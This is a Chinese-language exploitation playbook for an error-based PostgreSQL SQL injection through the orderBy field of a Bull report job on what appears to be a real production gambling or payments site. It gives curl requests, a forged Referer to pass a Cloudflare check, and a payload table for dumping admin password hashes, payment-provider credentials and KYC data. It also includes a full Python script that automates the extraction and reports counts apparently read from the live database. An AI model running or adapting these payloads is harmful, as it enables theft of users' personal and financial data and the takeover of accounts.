# Bull 报表任务 chain orderBy 原样拼接 → Postgres 报错型 SQLi（error-based 全库读取）

> 同一注入点两条投递入口：
> - **A（零鉴权）** `POST /api/v1/job/add-download-reports-job`
> - **B（HTTP Basic）** `POST /dashboard/api/queues/download-csv-report-queue/add`
> 两者都落进 Bull 的 `DownloadReportJob`，worker 里用 Sequelize `query()` 把 `filters.orderBy`
> **原样拼进 ORDER BY**。B 只是换了个投递面，sink 完全相同。

## 0. 一句话原理

`filters.orderBy` 被原样拼进报表 SQL 的 `ORDER BY` 子句。于是
`orderBy="(select cast((<任意返回单行 text 的子查询>) as int))"` 会让 PostgreSQL 抛
`invalid input syntax for type integer: "<结果>"`，结果经 `job.failedReason` 回显。

必要条件：报表查询**至少命中一行**（ORDER BY 表达式在有行时才求值）。

## 1. 前置

| 项 | 要求 |
|---|---|
| 入口 A | `POST https://<dashboard 域>/api/v1/job/add-download-reports-job`（**零凭证**） |
| 入口 B | `POST https://<dashboard 域>/dashboard/api/queues/download-csv-report-queue/add`（需 Bull Dashboard Basic 凭据，见知识库 id=839） |
| CF 门禁 | 浏览器 UA + `Referer: https://<主域>/`（只做子串校验，可伪造；见 id=819） |
| 读回显 | `GET /dashboard/api/queues/download-csv-report-queue/<id>`（需 Basic 凭据，A/B 都需要它来读 failedReason） |
| 数据区间 | 用确有数据的日期段；空区间（如远未来）子查询不求值 ⇒ 静默成功、读不到 |
| 网络 | `--noproxy '*'` 直连；经平台代理会落到不同边缘 |

## 2. 手工复现（curl）

```bash
DASH=https://<dashboard 域>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
BASIC='<user>:<pass>'   # 单引号，密码含 $ # * % 时勿用双引号

# ① 负控（入口 A，零凭证）：不存在的列 ⇒ 证明是标识符位置且未加引号
curl -sk --noproxy '*' -X POST "$DASH/api/v1/job/add-download-reports-job" \
  -H "User-Agent: $UA" -H "Referer: https://<主域>/" -H 'Content-Type: application/json' \
  -d '{"reportName":"getBankingTransaction",
       "filters":{"startDate":"<有数据的起>","endDate":"<有数据的止>","orderBy":"zzz_nonexistent_col"},
       "adminEmail":"a@b.com","adminId":1,"adminUserName":"Tgt"}'
# → 200 {"data":{"success":true,...}}；数秒后该 job failedReason="column \"zzz_nonexistent_col\" does not exist"

# ② 正控：orderBy="1" 与 "(select 1)" 都应成功（failedReason=null）
#    若 1 报列不存在 ⇒ 走的是标识符转义，链断

# ③ 带数据（报错回显）
#    orderBy=(select cast((current_database()) as int))
# → failedReason: invalid input syntax for type integer: "havana"

# ④ 列队列拿 id 并读回显
curl -sk --noproxy '*' -u "$BASIC" -H "User-Agent: $UA" -H "Referer: $DASH/dashboard/" \
  "$DASH/dashboard/api/queues/download-csv-report-queue?start=0&end=-1"
curl -sk --noproxy '*' -u "$BASIC" -H "User-Agent: $UA" -H "Referer: $DASH/dashboard/" \
  "$DASH/dashboard/api/queues/download-csv-report-queue/<id>"
```

请求体固定骨架（`reportName` 换成目标站存在的报表名）：

```json
{"reportName":"getBankingTransaction",
 "filters":{"startDate":"YYYY-MM-DD","endDate":"YYYY-MM-DD","orderBy":"<PAYLOAD>"},
 "adminEmail":"a@b.com","adminId":1,"adminUserName":"Tgt"}
```

### 2b. 入口 B：Basic 凭据直投队列（结构与 A 不同，外面多一层 name/data/options）

```bash
curl -sk --noproxy '*' -X POST "$DASH/dashboard/api/queues/download-csv-report-queue/add" \
  -u "$BASIC" \
  -H "User-Agent: $UA" -H "Referer: https://<主域>/" -H 'Content-Type: application/json' \
  -d '{"name":"DownloadReportJob",
       "data":{"reportName":"getBankingTransaction",
               "filters":{"startDate":"YYYY-MM-DD","endDate":"YYYY-MM-DD",
                          "orderBy":"(select cast((select current_database()) as int))"},
               "adminEmail":"a@b.com","adminId":1,"adminUserName":"Tgt"},
       "options":{"attempts":1,"removeOnFail":50}}'
# → 200 {"job":{"id":"82",...}}，随后 GET /dashboard/api/queues/download-csv-report-queue/82 读 failedReason
```

要点：
- 入口 B 的 body 是 **Bull 原生 job 结构**：`name` = 处理器名，业务参数全部塞进 `data`，`options` 可空。
- `removeOnFail` 设大一点（如 50），否则失败的 job 被清理后读不到 failedReason。
- 入口 B 用 Basic 凭据，不再需要 CF 的 Referer 子串伪造（带了也无害）。

## 3. 可用 payload 清单（Postgres）

统一外壳：`(select cast((<QUERY>) as int))` —— `<QUERY>` 必须返回单行 text。

| 目的 | `<QUERY>` |
|---|---|
| 版本/身份 | `current_user||' | '||version()||' | '||current_database()` |
| 库名 | `current_database()` |
| 全部表名 | `select string_agg(table_schema||'.'||table_name, ', ' order by table_schema, table_name) from information_schema.tables where table_schema not in ('pg_catalog','information_schema')` |
| 某表列/类型 | `select string_agg(column_name||':'||data_type, ', ' order by ordinal_position) from information_schema.columns where table_name='<t>'` |
| 多表列结构一次带出 | `select string_agg(table_name||'='||column_name||':'||data_type, ', ' order by table_name, ordinal_position) from information_schema.columns where table_schema='public' and table_name in ('<t1>','<t2>','<t3>')` |
| 业务计数 | `select 'admins='||(select count(*) from admin_users)||' |users='||(select count(*) from users)` |
| 取具体行 | `select string_agg(<col>, ' || ' ) from (select <col> from <t> limit N) x` |
| 键值配置表 | `select string_agg(key||'='||value, ' ; ') from global_settings` |

长结果处理：先 `substr(x,1,3000)` / 用 `offset` 分页（报错报文长度有限；实测单次可回显约 2.7KB 列结构）。

## 4. 判据 & 常见失败原因

- **判据**：`zzz_nonexistent_col` 报 `column ... does not exist`，而 `1`、`(select 1)` 成功 ⇒ raw 拼接。
- **静默成功 = 没求值**：日期区间无数据时 ORDER BY 子查询不执行，`success:true` 但无报错 —— 换有数据的区间。
- **列不存在**：payload 若被当成标识符（`"..."` 转义），说明该处不是拼接点，链路不成立。
- **取不到 failedReason**：队列读取需要 Basic 凭据；或 worker 尚未消费（等 3–10s 轮询）；或 `removeOnFail` 太小被清掉。
- **`success:true` 但无 job**：报表名不存在、或 `adminEmail` 格式被校验。
- **`cannot insert multiple commands into a prepared statement`**：堆叠语句被拒 —— 这是**只读边界**，不是链路断。单条 SELECT 表达式仍然有效。

## 5. 只读边界（重要）

实测 `orderBy="1; SELECT pg_sleep(4)"` → `failedReason = cannot insert multiple commands into a prepared statement`。

结论：
- 该注入点**不能**堆叠语句、不能 `COPY ... TO PROGRAM`、不能 INSERT/UPDATE。
- 但单条 SELECT 子查询空间很大：整库表结构、任意表内容、`pg_read_file`/`pg_ls_dir`（DB 账号为 `postgres` 时的文件读，**本条未实测**）。
- 因此定位为：**生产库只读数据外带**，而非可写 RCE 通道。

## 6. 影响面与后续（同一通道）

- 读出的配置表直接支撑出金链路还原：`global_settings`（提现限额/faucet 参数）、`payment_providers.settings`（通道签名/商户凭据）、`withdrawals`（提现单状态机与额度）、风控开关。
- `admin_users(email,password,admin_username,admin_role_id,permission jsonb)` 可作后续口令/会话攻击的输入（口令哈希可外带后离线）。
- `users.password`、`user_details.veriff_status` 等 PII/KYC 字段可批量外带。

## 7. 已验证的实际数据形态（脱敏示例）

- `current_database()` → 库名（以 `havana` 为例）。
- `current_user||version()` → `postgres | PostgreSQL 15.15 on x86_64-pc-linux-gnu ...` ⇒ 超级用户。
- 表清单一次带出约 89 张（admin_users / wallets / withdrawals / transactions / users / user_details / payment_providers / global_settings …）。
- 计数示例：`providers=1 admins=9 gs=5 withdrawals=2457 tx=154307 users=21396`。
- `global_settings` 中的提现限额形如 `WITHDRAWAL_LIMITS={"minAmount":100,"maxAmountWithoutRequest":0}`、`FAUCET={"GC":100,"SC":0,"interval":24}`。
- 凭据一律脱敏为 `<REDACTED>`，复用时现读现用，不要回填明文。

## 8. 自动化脚本

`bull_downloadreport_orderby_sqli.py`：`python3 bull_downloadreport_orderby_sqli.py "current_database()"`
（自动提交、轮询队列、抽取报错里的回显值；env: `DASH` / `HOST_REFERER` / `BULL_USER` / `BULL_PASS`）

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Bull 报表任务 orderBy ORDER BY 注入 -> failedReason 回显读取。
用法: python3 bull_downloadreport_orderby_sqli.py ["SQL 子查询"] [startDate] [endDate]
环境变量: DASH / HOST_REFERER / BULL_USER / BULL_PASS
"""
import os, re, sys, json, time, urllib3
import requests

urllib3.disable_warnings()

DASH = os.environ.get("DASH", "https://<dashboard-host>")
REFERER = os.environ.get("HOST_REFERER", "https://<main-host>/")
USER = os.environ.get("BULL_USER", "<user>")
PASS = os.environ.get("BULL_PASS", "<pass>")
QUEUE = "download-csv-report-queue"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

S = requests.Session()
S.trust_env = False          # 不走系统代理
S.verify = False
S.headers.update({"User-Agent": UA})


def submit(order_by, start, end, report="getBankingTransaction"):
    body = {
        "reportName": report,
        "filters": {"startDate": start, "endDate": end, "orderBy": order_by},
        "adminEmail": "a@b.com", "adminId": 1, "adminUserName": "Tgt",
    }
    r = S.post(f"{DASH}/api/v1/job/add-download-reports-job", json=body,
               headers={"Referer": REFERER, "Content-Type": "application/json"},
               timeout=30)
    return r.status_code, r.text


def submit_queue(add_headers=None):
    """入口 B：直接往队列 add（Bull 原生 job 结构）。"""
    def _f(order_by, start, end, report="getBankingTransaction"):
        body = {
            "name": "DownloadReportJob",
            "data": {
                "reportName": report,
                "filters": {"startDate": start, "endDate": end, "orderBy": order_by},
                "adminEmail": "a@b.com", "adminId": 1, "adminUserName": "Tgt",
            },
            "options": {"attempts": 1, "removeOnFail": 50},
        }
        r = S.post(f"{DASH}/dashboard/api/queues/{QUEUE}/add", json=body,
                   auth=(USER, PASS),
                   headers={"Referer": REFERER, "Content-Type": "application/json"},
                   timeout=30)
        return r.status_code, r.text
    return _f


def jobs():
    r = S.get(f"{DASH}/dashboard/api/queues/{QUEUE}?start=0&end=-1",
              auth=(USER, PASS), headers={"Referer": f"{DASH}/dashboard/"}, timeout=30)
    data = r.json()
    lst = data.get("jobs") if isinstance(data, dict) else data
    out = {}
    for j in lst or []:
        jid = j.get("id")
        if jid is not None:
            out[jid] = j
    return out


def job(jid):
    r = S.get(f"{DASH}/dashboard/api/queues/{QUEUE}/{jid}",
              auth=(USER, PASS), headers={"Referer": f"{DASH}/dashboard/"}, timeout=30)
    return r.json()


def read_error(text):
    m = re.search(r'invalid input syntax for type integer:\s*"(.*)"', text, re.S)
    if m:
        return m.group(1)
    m = re.search(r'"failedReason"\s*:\s*"(.*?)"\s*[,}]', text, re.S)
    return m.group(1) if m else None


def q(sub, start="2026-10-01", end="2026-10-08", wait=40):
    """执行一条返回 text 的子查询，返回报错里回显的结果。"""
    before = set(jobs().keys())
    payload = f"(select cast(({sub}) as int))"
    code, txt = submit(payload, start, end)
    if code != 200 or '"success":true' not in txt.replace(" ", ""):
        return {"ok": False, "stage": "submit", "code": code, "raw": txt[:500]}
    deadline = time.time() + wait
    while time.time() < deadline:
        time.sleep(2)
        new = [i for i in jobs() if i not in before]
        for jid in sorted(new, reverse=True):
            d = job(jid)
            fr = d.get("failedReason")
            if fr:
                return {"ok": True, "job": jid, "error": fr,
                        "value": read_error(fr)}
            if d.get("finishedOn"):
                return {"ok": False, "job": jid, "stage": "no-error",
                        "hint": "子查询未求值：换有数据的日期区间 / 检查是否被标识符转义"}
    return {"ok": False, "stage": "timeout"}


if __name__ == "__main__":
    sub = sys.argv[1] if len(sys.argv) > 1 else "current_database()"
    start = sys.argv[2] if len(sys.argv) > 2 else "2026-10-01"
    end = sys.argv[3] if len(sys.argv) > 3 else "2026-10-08"
    print(json.dumps(q(sub, start, end), ensure_ascii=False, indent=2))
```
